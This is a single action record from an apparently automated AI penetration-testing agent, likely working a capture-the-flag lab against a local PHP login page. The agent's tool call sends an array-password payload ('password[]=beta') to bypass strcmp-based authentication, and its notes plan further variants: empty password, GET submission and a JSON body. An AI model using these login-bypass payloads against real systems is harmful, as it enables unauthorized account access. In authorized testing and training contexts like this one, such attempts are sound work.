# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 各常规路径已否定，测试PHP类型混淆/数组密码等登录逻辑差异变体

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 与536字节Error!基线对比; 出现Welcome/跳转/受保护内容即逻辑绕过成功, 否则换变体继续","directly_call_identifier":"login_array_password_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"username=beta\u0026password[]=beta","redirect-times":3,"regexp-match":"Welcome|flag\\{|FLAG|Error|connected|user","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/login.php"},"human_readable_thought":"各常规路径已否定，测试PHP类型混淆/数组密码等登录逻辑差异变体","identifier":"login_logic_bypass_variants","next_movements":[{"content":"测试登录逻辑差异变体：password[]=数组绕过strcmp、空密码、GET方式提交、JSON body等，与536字节Error!基线对比","id":"auth_logic_bypass_exec","op":"add"}],"server_name":""}
```

